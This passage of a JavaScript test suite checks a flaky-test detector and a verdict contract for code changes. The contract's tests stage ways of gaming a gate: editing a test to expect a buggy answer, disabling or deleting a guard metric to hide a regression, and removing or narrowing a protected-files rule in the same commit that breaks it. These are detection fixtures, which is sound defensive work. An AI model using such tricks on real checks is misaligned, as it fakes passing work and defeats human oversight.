  assert.ok(time.every((v) => v.env && v.env.TZ));
  const seedV = flakyAxisVariants('seed', 'vitest', 'npx vitest run');
  assert.ok(seedV.every((v) => v.cmd.includes('--sequence.seed=')));
  const seedFallback = flakyAxisVariants('seed', 'node', 'node --test');
  assert.ok(seedFallback.every((v) => v.env && v.env.PW_SEED));
  assert.equal(flakyAxisVariants('order', 'node', 'node --test'), null);
  assert.equal(flakyAxisVariants('db', 'rspec', 'bundle exec rspec'), null);
});

test('flaky: score = harmonic_belt weights, base instability 30, clamped at 100', () => {
  assert.equal(flakyScore([], false), 0);
  assert.equal(flakyScore(['time'], false), 25);
  assert.equal(flakyScore(['seed'], false), 20);
  assert.equal(flakyScore([], true), 30);
  assert.equal(flakyScore(['seed', 'order', 'time', 'db'], false), 90);
  assert.equal(flakyScore(['seed', 'order', 'time', 'db'], true), 30); // unstable base → axis flips unattributable
  assert.equal(Object.values(FLAKY_WEIGHTS).reduce((a, b) => a + b, 0), 90);
});

// -------------------------------------------------------- integration: flaky
function flakyRepo(testFiles, config) {
  const d = mkdtempSync(join(tmpdir(), 'pw-flaky-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\nstate.tmp\n');
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify(config));
  for (const [name, body] of Object.entries(testFiles)) writeFileSync(join(d, name), body);
  commitAll(d, 'base');
  return d;
}
// (named apart from the CommonJS NODE_TEST main's tests declare further down)
const FLAKY_NODE_TEST = (body) => `import { test } from 'node:test';\nimport assert from 'node:assert/strict';\n${body}\n`;

test('flaky: stable suite → STABLE, score 0, order/db reported skipped', () => {
  const d = flakyRepo(
    { 'ok.test.mjs': FLAKY_NODE_TEST(`test('ok', () => assert.ok(true));`) },
    { linkNodeModules: false, env: { TZ: 'UTC' },
      metrics: [{ name: 'tests_pass', cmd: 'node --test ok.test.mjs', direction: 'pass', extract: 'exit', guard: true }] });
  const r = pw(d, ['flaky', '--json']);
  const rep = JSON.parse(r.out);
  assert.equal(r.code, 0);
  assert.equal(rep.verdict, 'STABLE'); assert.equal(rep.score, 0); assert.equal(rep.baseUnstable, false);
  assert.ok(rep.skipped.some((s) => s.axis === 'order'));
  assert.ok(rep.skipped.some((s) => s.axis === 'db'));
  rmSync(d, { recursive: true, force: true });
});

test('flaky: TZ-dependent test flips the time axis (score 25, exit 1, fix suggested)', () => {
  const d = flakyRepo(
    { 'tz.test.mjs': FLAKY_NODE_TEST(`test('tz', () => { const t = 1750000000000; assert.equal(new Date(t).getHours(), new Date(t).getUTCHours()); });`) },
    { linkNodeModules: false, env: { TZ: 'UTC' },
      metrics: [{ name: 'tests_pass', cmd: 'node --test tz.test.mjs', direction: 'pass', extract: 'exit', guard: true }] });
  const r = pw(d, ['flaky', '--axes', 'time', '--json']);
  const rep = JSON.parse(r.out);
  assert.equal(r.code, 1);
  assert.deepEqual(rep.flipped, ['time']); assert.equal(rep.score, 25); assert.equal(rep.verdict, 'FLAKY');
  assert.equal(rep.baseOutcome, 'pass');
  assert.ok(rep.axes.time.probes.some((p) => p.label === 'TZ=UTC' && !p.flip));
  assert.ok(rep.fixes.some((f) => f.axis === 'time'));
  rmSync(d, { recursive: true, force: true });
});

test('flaky: seed dependence via PW_SEED env fallback flips the seed axis', () => {
  const d = flakyRepo(
    { 'seed.test.mjs': FLAKY_NODE_TEST(`test('seed', () => assert.notEqual(process.env.PW_SEED, '1337'));`) },
    { linkNodeModules: false,
      metrics: [{ name: 'tests_pass', cmd: 'node --test seed.test.mjs', direction: 'pass', extract: 'exit', guard: true }] });
  const r = pw(d, ['flaky', '--axes', 'seed', '--json']);
  const rep = JSON.parse(r.out);
  assert.equal(r.code, 1);
  assert.deepEqual(rep.flipped, ['seed']); assert.equal(rep.score, 20);
  const flips = rep.axes.seed.probes.filter((p) => p.flip);
  assert.equal(flips.length, 1); assert.match(flips[0].label, /1337/);
  rmSync(d, { recursive: true, force: true });
});

test('flaky: order dependence flips via config-provided variants', () => {
  // plain sequential node scripts: argv order IS execution order (node --test sorts files itself,
  // so it cannot express this axis, which is exactly why the axis is config-only for node)
  const d = flakyRepo(
    { 'a.mjs': `import { writeFileSync } from 'node:fs'; writeFileSync('state.tmp', 'x');`,
      'b.mjs': `import { existsSync } from 'node:fs'; process.exit(existsSync('state.tmp') ? 0 : 1);` },
    { linkNodeModules: false,
      metrics: [{ name: 'tests_pass', cmd: 'rm -f state.tmp && node a.mjs && node b.mjs', direction: 'pass', extract: 'exit', guard: true }],
      flaky: { axes: { order: { variants: [{ label: 'reversed file order', cmd: 'rm -f state.tmp && node b.mjs && node a.mjs' }] } } } });
  const r = pw(d, ['flaky', '--axes', 'order', '--json']);
  const rep = JSON.parse(r.out);
  assert.equal(r.code, 1);
  assert.deepEqual(rep.flipped, ['order']); assert.equal(rep.score, 25);
  assert.ok(rep.fixes.some((f) => f.axis === 'order'));
  rmSync(d, { recursive: true, force: true });
});

test('flaky: --cmd works without any config file', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-flaky-nocfg-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'ok.test.mjs'), FLAKY_NODE_TEST(`test('ok', () => assert.ok(true));`));
  commitAll(d, 'base');
  const r = pw(d, ['flaky', '--cmd', 'node --test ok.test.mjs', '--axes', 'seed', '--json']);
  const rep = JSON.parse(r.out);
  assert.equal(r.code, 0); assert.equal(rep.verdict, 'STABLE');
  rmSync(d, { recursive: true, force: true });
});

// A verdict needs something measured. Each of these read STABLE or FLAKY before, with nothing behind it.
const FLAKY_OK = { 'ok.test.mjs': FLAKY_NODE_TEST(`test('ok', () => assert.ok(true));`) };
const FLAKY_PASS = { name: 'tests_pass', cmd: 'node --test ok.test.mjs', direction: 'pass', extract: 'exit', guard: true };

test('flaky: a test command that never ran is INCONCLUSIVE (exit 3), never STABLE', () => {
  const d = flakyRepo(FLAKY_OK, { linkNodeModules: false, metrics: [FLAKY_PASS] });
  const r = pw(d, ['flaky', '--cmd', 'no-such-runner-pw-xyz --test', '--json']);
  const rep = JSON.parse(r.out.slice(r.out.indexOf('{')));
  assert.equal(r.code, 3);
  assert.equal(rep.verdict, 'INCONCLUSIVE'); assert.equal(rep.baseOutcome, 'never ran');
  assert.match(rep.reason, /never ran/);
  assert.deepEqual(rep.axes, {}); assert.deepEqual(rep.fixes, []);
  assert.equal(rep.skipped.length, 4);
  rmSync(d, { recursive: true, force: true });
});

test('flaky: a suite red on every run with no flip is INCONCLUSIVE, and a red suite one variant turns green is still attributed', () => {
  const red = flakyRepo({ 'red.test.mjs': FLAKY_NODE_TEST(`test('red', () => assert.ok(false));`) },
    { linkNodeModules: false, metrics: [{ ...FLAKY_PASS, cmd: 'node --test red.test.mjs' }] });
  const r = pw(red, ['flaky', '--axes', 'seed,time', '--json']);
  const rep = JSON.parse(r.out);
  assert.equal(r.code, 3);
  assert.equal(rep.verdict, 'INCONCLUSIVE'); assert.equal(rep.baseOutcome, 'fail'); assert.match(rep.reason, /red suite/);
  rmSync(red, { recursive: true, force: true });

  const d = flakyRepo({ 'seed.test.mjs': FLAKY_NODE_TEST(`test('seed', () => assert.equal(process.env.PW_SEED, '1337'));`) },
    { linkNodeModules: false, metrics: [{ ...FLAKY_PASS, cmd: 'node --test seed.test.mjs' }] });
  const r2 = pw(d, ['flaky', '--axes', 'seed', '--json']);
  const rep2 = JSON.parse(r2.out);
  assert.equal(r2.code, 1);
  assert.equal(rep2.baseOutcome, 'fail'); assert.deepEqual(rep2.flipped, ['seed']); assert.equal(rep2.verdict, 'FLAKY');
  rmSync(d, { recursive: true, force: true });
});

test('flaky: a variant the runner refuses is reported as could not run, never counted as a flip', () => {
  // node says "bad option" and exits 9: the probe failed, and the tests were never asked
  const d = flakyRepo(FLAKY_OK, { linkNodeModules: false, metrics: [FLAKY_PASS],
    flaky: { axes: { order: { variants: [{ label: 'an option node does not take', cmd: 'node --no-such-option-pw-xyz --test ok.test.mjs' }] } } } });
  const r = pw(d, ['flaky', '--axes', 'order', '--json']);
  const rep = JSON.parse(r.out);
  assert.equal(r.code, 0);
  assert.equal(rep.verdict, 'STABLE'); assert.deepEqual(rep.flipped, []); assert.equal(rep.score, 0);
  const s = rep.skipped.find((x) => x.axis === 'order');
  assert.ok(s, 'the axis is reported as skipped'); assert.match(s.reason, /could not run/); assert.match(s.reason, /bad option/);
  rmSync(d, { recursive: true, force: true });
});

test('flaky: a flip that does not repeat is the suite flipping at rest, not put on the axis', () => {
  // the variant fails the first time it runs and passes after: nothing about "order" made it fail
  const d = flakyRepo(FLAKY_OK, { linkNodeModules: false, metrics: [FLAKY_PASS],
    flaky: { axes: { order: { variants: [{ label: 'fails once', cmd: 'if [ -f seen.tmp ]; then node --test ok.test.mjs; else touch seen.tmp; exit 1; fi' }] } } } });
  const r = pw(d, ['flaky', '--axes', 'order', '--json']);
  const rep = JSON.parse(r.out);
  assert.equal(r.code, 1);
  assert.deepEqual(rep.flipped, []); assert.equal(rep.baseUnstable, true); assert.equal(rep.score, 30);
  assert.deepEqual(rep.unrepeated, [{ axis: 'order', label: 'fails once' }]);
  assert.deepEqual(rep.fixes.map((f) => f.axis), ['base']);
  assert.equal(rep.axes.order.flipped, false);
  rmSync(d, { recursive: true, force: true });
});

test('flaky: a contract value that is no number, or variants that are no list, is a usage error (64), never a verdict', () => {
  for (const [flaky, said] of [[{ runs: 'many' }, /"runs"/], [{ runs: 1 }, /"runs"/], [{ threshold: 'high' }, /"threshold"/], [{ budget: -1 }, /"budget"/],
    [{ timeoutSec: 0 }, /"timeoutSec"/], [{ axes: { order: { variants: 'reversed' } } }, /"variants"/], [{ axes: { order: { variants: [{ label: 'no command' }] } } }, /"variants"/],
    [{ axes: { tmie: { variants: [{ label: 'x', env: { TZ: 'UTC' } }] } } }, /not an axis/]]) {
    const d = flakyRepo(FLAKY_OK, { linkNodeModules: false, metrics: [FLAKY_PASS], flaky });
    const r = pw(d, ['flaky', '--json']);
    assert.equal(r.code, 64, `${JSON.stringify(flaky)} gave exit ${r.code}: ${r.out.slice(0, 200)}`);
    assert.match(r.out, said);
    rmSync(d, { recursive: true, force: true });
  }
});

// ======================================================================================
// Public library API + the Verified-Outcome Contract (INTEGRATE.md / CONTRACT.md)
// ======================================================================================

// ---------------------------------------------------------------- unit: Section 1 + vocab
test('verdictExitCode: the Section 1 verdict -> exit-code mapping', () => {
  assert.equal(verdictExitCode('pass'), 0);
  assert.equal(verdictExitCode('fail'), 1);
  assert.equal(verdictExitCode('gamed'), 2);
  assert.equal(verdictExitCode('inconclusive'), 3);
});
test('contract vocab exports are the fixed Section 2 sets', () => {
  assert.deepEqual([...VERDICTS], ['pass', 'fail', 'gamed', 'inconclusive']);
  assert.deepEqual([...DIRECTIONS], ['up', 'down', 'pass']);
  assert.deepEqual([...METRIC_STATUSES], ['improved', 'regressed', 'unchanged', 'inconclusive', 'unmeasurable']);
  assert.equal(CONTRACT_VERSION, '1');
});

// ---------------------------------------------------------- unit: conformsToContract
const validReport = () => ({
  base: 'a1b2c3d', head: 'e4f5g6h', mode: 'refs', repeat: 3, cohort: 'ci', verdict: 'pass',
  subsystems: ['api'],
  metrics: [{ name: 'tests_pass', direction: 'pass', guard: true, before: 1, after: 1, delta: 0, status: 'unchanged', ok: true, confidence: 'high', noise: 0 }],
});
test('conformsToContract: a well-formed Section 2 report conforms', () => {
  const r = conformsToContract(validReport());
  assert.equal(r.ok, true, r.errors.join('; '));
});
test('conformsToContract: rejects an unknown verdict', () => {
  const r = conformsToContract({ ...validReport(), verdict: 'green' });
  assert.equal(r.ok, false);
  assert.match(r.errors.join(' '), /verdict must be one of/);
});
test('conformsToContract: rejects a bad metric status and direction', () => {
  const rep = validReport(); rep.metrics[0].status = 'ok'; rep.metrics[0].direction = 'sideways';
  const r = conformsToContract(rep);
  assert.equal(r.ok, false);
  assert.match(r.errors.join(' '), /status must be one of/);
  assert.match(r.errors.join(' '), /direction must be one of/);
});
test('conformsToContract: a pass may not hide a guarded regression', () => {
  const rep = validReport(); rep.metrics[0].ok = false; // guard:true + ok:false but verdict stays pass
  const r = conformsToContract(rep);
  assert.equal(r.ok, false);
  assert.match(r.errors.join(' '), /guarded metric regressed/);
});
test('conformsToContract: a gamed verdict must point at a gamed metric', () => {
  const r = conformsToContract({ ...validReport(), verdict: 'gamed' });
  assert.equal(r.ok, false);
  assert.match(r.errors.join(' '), /no metric is gamed/);
});
test('conformsToContract: a non-object is rejected cleanly', () => {
  assert.equal(conformsToContract(null).ok, false);
  assert.equal(conformsToContract('x').ok, false);
});

// -------------------------------------------------------- integration: check() in process
test('check(): returns the Section 2 verdict in process and never exits (pass on a real fix)', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'a\nb\n'); commitAll(d, 'improve in source');
  const report = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(report.verdict, 'pass', JSON.stringify(report.metrics));
  assert.equal(verdictExitCode(report.verdict), 0);
  assert.equal(conformsToContract(report).ok, true, conformsToContract(report).errors.join('; '));
  assert.equal(report.metrics.find((m) => m.name === 'todos').status, 'improved');
  rmSync(d, { recursive: true, force: true });
});
test('check(): verdict gamed when the win came from editing the test, not the source', () => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'node --test calc.test.mjs 2>&1', extract: 'exit', direction: 'pass', guard: true }]);
  writeFileSync(join(d, 'calc.mjs'), 'export const sub = (a, b) => a + b;\n'); // BUG: should be a - b
  writeFileSync(join(d, 'calc.test.mjs'), "import { test } from 'node:test'; import assert from 'node:assert'; import { sub } from './calc.mjs'; test('sub', () => assert.strictEqual(sub(5, 3), 2));\n");
  commitAll(d, 'base: red test, buggy source');
  writeFileSync(join(d, 'calc.test.mjs'), "import { test } from 'node:test'; import assert from 'node:assert'; import { sub } from './calc.mjs'; test('sub', () => assert.strictEqual(sub(5, 3), 8));\n");
  commitAll(d, 'game it: edit the test to expect the buggy answer');
  const report = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(report.verdict, 'gamed', JSON.stringify(report.metrics));
  assert.equal(verdictExitCode(report.verdict), 2);
  assert.ok(report.metrics.find((m) => m.gamed === true), 'a metric is flagged gamed');
  assert.equal(conformsToContract(report).ok, true, conformsToContract(report).errors.join('; '));
  rmSync(d, { recursive: true, force: true });
});
test('check(): with auto:false throws (does not exit) on a missing config', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-nocfg-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'x.js'), '1\n'); commitAll(d, 'base');
  assert.throws(() => check({ repo: d, auto: false }), (e) => e.name === 'ConfigError' && e.exitCode === 64 && /no promptwheel\.config\.json/.test(e.message));
  // the other two preconditions carry the same name and code
  assert.throws(() => check({ repo: d, config: { metrics: [] } }), (e) => e.name === 'ConfigError' && e.exitCode === 64);
  const notRepo = mkdtempSync(join(tmpdir(), 'pw-norepo-'));
  assert.throws(() => check({ repo: notRepo }), (e) => e.name === 'ConfigError' && e.exitCode === 64 && /not inside a git repository/.test(e.message));
  rmSync(notRepo, { recursive: true, force: true });
  rmSync(d, { recursive: true, force: true });
});
test('check(): accepts an in-process config object (no config file needed)', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-inlinecfg-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'a\nb\n'); commitAll(d, 'improve');
  const report = check({ repo: d, base: 'HEAD~1', head: 'HEAD', config: { linkNodeModules: false, metrics: [TODOS] } });
  assert.equal(report.verdict, 'pass', JSON.stringify(report.metrics));
  assert.throws(() => check({ repo: d, config: { metrics: [] } }), /non-empty array/);
  rmSync(d, { recursive: true, force: true });
});

// ---------------------------------------------------- integration: gate integrity (Section 3)
test('gate integrity: disabling a guard to hide a regression reads GAMED', () => {
  const d = tmpRepo([TODOS]);                        // todos is a guard (direction down)
  writeFileSync(join(d, 'app.js'), 'clean\n'); commitAll(d, 'base: 0 TODOs, guard on');
  // head: ADD a regression (2 TODOs) AND disable the guard in the same diff
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\n');
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [{ ...TODOS, guard: false }] }));
  commitAll(d, 'regress + disable the guard');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'gamed', JSON.stringify(r));
  assert.ok(r.gate && Array.isArray(r.gate.weakened) && r.gate.weakened.some((w) => w.name === 'todos'), 'gate weakening recorded');
  assert.notEqual(r.gate.fingerprint.base, r.gate.fingerprint.head);
  assert.equal(conformsToContract(r).ok, true, conformsToContract(r).errors.join('; '));
  rmSync(d, { recursive: true, force: true });
});
test('gate integrity: disabling a guard that was NOT regressing is not gaming (no false positive)', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\n'); commitAll(d, 'base: 1 TODO');
  // head: a real improvement in source (0 TODOs) AND retire the guard (legit config cleanup)
  writeFileSync(join(d, 'app.js'), 'clean\n');
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [{ ...TODOS, guard: false }] }));
  commitAll(d, 'improve + retire the guard');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'pass', JSON.stringify(r));
  assert.ok(!r.gate.weakened, 'no weakening flagged when the dropped guard was not regressing');
  rmSync(d, { recursive: true, force: true });
});
test('gate integrity: fingerprint present, and identical when the gate is unchanged', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'a\nb\n'); commitAll(d, 'improve, gate unchanged');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'pass');
  assert.equal(r.gate.fingerprint.base, r.gate.fingerprint.head, 'identical gate -> identical fingerprint');
  assert.match(r.gate.fingerprint.head, /^[0-9a-f]{16}$/);
  rmSync(d, { recursive: true, force: true });
});
test('gate integrity: deleting a guarded metric that regressed reads GAMED', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'clean\n'); commitAll(d, 'base: guard present');
  // head: regress AND remove the metric entirely from the config
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\nc // TODO\n');
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [{ name: 'noop', cmd: 'echo 1', extract: 'number', direction: 'up', guard: false }] }));
  commitAll(d, 'regress + delete the guard metric');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'gamed', JSON.stringify(r));
  assert.ok(r.gate.weakened.some((w) => w.name === 'todos' && w.change === 'guard-removed'), 'removed guard recorded');
  rmSync(d, { recursive: true, force: true });
});

test('gate integrity: an unchanged mandate (local or inherited) yields identical fingerprints; a deleted mandate changes it and the report says so', () => {
  const MD = { name: 'no-secrets', paths: ['secrets.json'], reason: 'frozen' };
  const mk = (baseCfg, headCfg, extra = {}) => {
    const d = tmpRepo([TODOS]);
    for (const [f, c] of Object.entries(extra)) writeFileSync(join(d, f), JSON.stringify(c));
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify(baseCfg));
    writeFileSync(join(d, 'secrets.json'), '{"v":1}\n'); writeFileSync(join(d, 'app.js'), 'x // TODO\n'); commitAll(d, 'base');
    writeFileSync(join(d, 'app.js'), 'x\n');                                   // a real source win, protected path untouched
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify(headCfg));
    commitAll(d, 'head');
    return d;
  };
  // 1. same mandate at both refs -> same fingerprint, nothing flagged (this was FALSE in 0.7.4: base never collected mandates)
  let d = mk({ linkNodeModules: false, mandates: [MD], metrics: [TODOS] }, { linkNodeModules: false, mandates: [MD], metrics: [TODOS] });
  let r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'pass');
  assert.equal(r.gate.fingerprint.base, r.gate.fingerprint.head, 'unchanged mandate must not perturb the fingerprint');
  assert.ok(!r.gate.changed);
  rmSync(d, { recursive: true, force: true });
  // 1b. the same, with the mandate INHERITED through extends at both refs
  const inh = { linkNodeModules: false, extends: './base.json', metrics: [TODOS] };
  d = mk(inh, inh, { 'base.json': { mandates: [MD], metrics: [] } });
  r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.gate.fingerprint.base, r.gate.fingerprint.head, 'an inherited mandate resolves the same at base and head');
  assert.ok(!r.gate.changed);
  rmSync(d, { recursive: true, force: true });
  // 2. mandate quietly deleted at head -> different fingerprint, gate.changed, and the human report names it
  d = mk({ linkNodeModules: false, mandates: [MD], metrics: [TODOS] }, { linkNodeModules: false, mandates: [], metrics: [TODOS] });
  r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.notEqual(r.gate.fingerprint.base, r.gate.fingerprint.head, 'deleting a mandate must change the fingerprint (tamper-evident)');
  assert.equal(r.gate.changed, true);
  assert.equal(conformsToContract(r).ok, true, conformsToContract(r).errors.join('; '));
  const cli = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.match(cli.out, /gate definition changed/);
  assert.match(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--markdown']).out, /Gate definition changed/);
  rmSync(d, { recursive: true, force: true });
});

test('mandates: deleting a mandate in the same change that violates it does not clear it (base mandates stay in force)', () => {
  const MD = { name: 'no-secrets', paths: ['secrets.json'], reason: 'frozen' };
  const mk = (touchProtected) => {
    const d = tmpRepo([TODOS]);
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, mandates: [MD], metrics: [TODOS] }));
    writeFileSync(join(d, 'secrets.json'), '{"v":1}\n'); writeFileSync(join(d, 'app.js'), 'x // TODO\n'); commitAll(d, 'base');
    writeFileSync(join(d, 'app.js'), 'x\n');
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [TODOS] }));   // mandate deleted at head
    if (touchProtected) writeFileSync(join(d, 'secrets.json'), '{"v":2}\n');
    commitAll(d, 'head');
    return d;
  };
  // the bypass: delete the rule and break it in one commit -> still FAIL, reported as removed, exit 1
  let d = mk(true);
  let r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'fail');
  assert.ok(r.mandates && r.mandates[0].name === 'no-secrets' && r.mandates[0].removed === true, JSON.stringify(r.mandates));
  assert.equal(r.gate.changed, true);
  assert.equal(conformsToContract(r).ok, true, conformsToContract(r).errors.join('; '));
  const cli = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(cli.code, 1);
  assert.match(cli.out, /MANDATE "no-secrets" violated/);
  assert.match(cli.out, /deleted in this same change/);
  // without gaming detection the base mandates are still enforced
  r = check({ repo: d, base: 'HEAD~1', head: 'HEAD', detectGaming: false });
  assert.equal(r.verdict, 'fail');
  rmSync(d, { recursive: true, force: true });
  // retiring the mandate in its own change (protected path untouched): held to a person's reason since 0.9.2, as the
  // contract's own rule; with one, PASS, and the fingerprint change still recorded
  d = mk(false);
  r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'fail');
  assert.ok(r.mandates && r.mandates.length === 1 && r.mandates[0].name === 'contract-frozen' && r.mandates[0].implicit === true, JSON.stringify(r.mandates));
  assert.deepEqual(r.mandates[0].weakens, ['no-secrets: taken out of the contract']);
  r = check({ repo: d, base: 'HEAD~1', head: 'HEAD', allow: 'the rule is retired' });
  assert.equal(r.verdict, 'pass');
  assert.equal(r.gate.changed, true);
  rmSync(d, { recursive: true, force: true });
});

test('mandates: narrowing a mandate in the same change that violates it does not clear it (the base version stays in force, reported as edited)', () => {
  const mk = (touchProtected) => {
    const d = tmpRepo([TODOS]);
    mkdirSync(join(d, 'test', 'legacy'), { recursive: true });
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, mandates: [{ name: 'tests', paths: ['test/**'], reason: 'frozen' }], metrics: [TODOS] }));
    writeFileSync(join(d, 'test', 'a.js'), '1\n'); writeFileSync(join(d, 'test', 'legacy', 'b.js'), '1\n'); writeFileSync(join(d, 'app.js'), 'x // TODO\n'); commitAll(d, 'base');
    writeFileSync(join(d, 'app.js'), 'x\n');
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, mandates: [{ name: 'tests', paths: ['test/legacy/**'], reason: 'frozen' }], metrics: [TODOS] }));   // narrowed at head
    if (touchProtected) writeFileSync(join(d, 'test', 'a.js'), '2\n');   // outside the narrowed paths, inside the base ones
    commitAll(d, 'head');
    return d;
  };
  let d = mk(true);
  let r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'fail');
  assert.ok(r.mandates && r.mandates.length === 1 && r.mandates[0].name === 'tests' && r.mandates[0].edited === true && !r.mandates[0].removed, JSON.stringify(r.mandates));
  assert.deepEqual(r.mandates[0].files, ['test/a.js']);
  assert.equal(conformsToContract(r).ok, true, conformsToContract(r).errors.join('; '));
  const cli = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(cli.code, 1);
  assert.match(cli.out, /MANDATE "tests" violated/);
  assert.match(cli.out, /edited in this same change/);
  rmSync(d, { recursive: true, force: true });
  // narrowing the rule in its own change (nothing protected touched): held to a person's reason since 0.9.2; with one,
  // PASS, and the fingerprint change still recorded
  d = mk(false);
  r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'fail');
  assert.deepEqual(r.mandates[0].weakens, ['tests: paths taken out (test/**)']);
  r = check({ repo: d, base: 'HEAD~1', head: 'HEAD', allow: 'the rule is narrowed on purpose' });
  assert.equal(r.verdict, 'pass');
  assert.equal(r.gate.changed, true);
  rmSync(d, { recursive: true, force: true });
});

test('mandates: a change that takes a rule out or loosens it fails without a person\'s reason, though the contract has no contract-frozen rule (0.9.2)', () => {
  const HARD = { name: 'tests', paths: ['test/**'], reason: 'frozen' };
  const mk = (baseRules, headRules, msg = 'head') => {
    const d = tmpRepo([TODOS]);
    mkdirSync(join(d, 'test'), { recursive: true });
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, mandates: baseRules, metrics: [TODOS] }));
    writeFileSync(join(d, 'test', 'a.js'), '1\n'); writeFileSync(join(d, 'app.js'), 'x // TODO\n'); commitAll(d, 'base');
    writeFileSync(join(d, 'app.js'), 'x\n');   // a real source win; nothing a rule protects is touched
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, mandates: headRules, metrics: [TODOS] }));
    commitAll(d, msg);
    return d;
  };
  const run = (d, allow) => check({ repo: d, base: 'HEAD~1', head: 'HEAD', ...(allow ? { allow } : {}) });
  // each way of loosening the one rule: held as the contract's own rule, which a person's reason lets through
  const loosened = (head, said) => {
    const d = mk([HARD], head);
    try {
      const r = run(d);
      assert.equal(r.verdict, 'fail', said);
      assert.equal(r.mandates.length, 1, `${said}: ${JSON.stringify(r.mandates)}`);
      const m = r.mandates[0];
      assert.equal(m.name, 'contract-frozen', said); assert.equal(m.implicit, true, said); assert.equal(m.allowable, 'flag', said);
      assert.deepEqual(m.files, ['promptwheel.config.json'], said);
      assert.ok(Array.isArray(m.weakens) && m.weakens.length === 1 && m.weakens[0].startsWith('tests: '), `${said}: ${JSON.stringify(m.weakens)}`);
      assert.deepEqual(r.allowable, ['mandate:contract-frozen'], said);
      assert.equal(conformsToContract(r).ok, true, conformsToContract(r).errors.join('; '));
      const a = run(d, 'the rule is retired on purpose');
      assert.equal(a.verdict, 'pass', `${said}, with a person's reason`);
      assert.deepEqual(a.allowed.cleared, ['mandate:contract-frozen'], said);
      return m.weakens[0];
    } finally { rmSync(d, { recursive: true, force: true }); }
  };
  assert.match(loosened([], 'taken out'), /taken out/);
  assert.match(loosened([{ ...HARD, paths: ['test/legacy/**'] }], 'narrowed'), /test\/\*\*/);
  assert.match(loosened([{ ...HARD, allowable: 'flag' }], 'now takes a reason'), /reason/);
  assert.match(loosened([{ ...HARD, knownSafe: true }], 'known-safe edits let through'), /known-safe/);
  // a commit trailer is no person's reason: it clears nothing here
  let d = mk([HARD], [], 'drop the rule\n\nSawbuck-Allow: retired');
  assert.equal(run(d).verdict, 'fail', 'a trailer does not let a loosened rule through');
  rmSync(d, { recursive: true, force: true });
  // stricter is free: a rule added, paths added, a reason taken away, the same rule under a new name
  for (const [base, head, said] of [
    [[HARD], [HARD, { name: 'docs', paths: ['docs/**'], reason: 'x' }], 'a rule added'],
    [[HARD], [{ ...HARD, paths: ['test/**', 'spec/**'] }], 'paths added'],
    [[{ ...HARD, allowable: 'flag' }], [HARD], 'a reason taken away'],
    [[HARD], [{ ...HARD, name: 'tests-frozen' }], 'renamed, the same paths'],
  ]) {
    d = mk(base, head);
    const r = run(d);
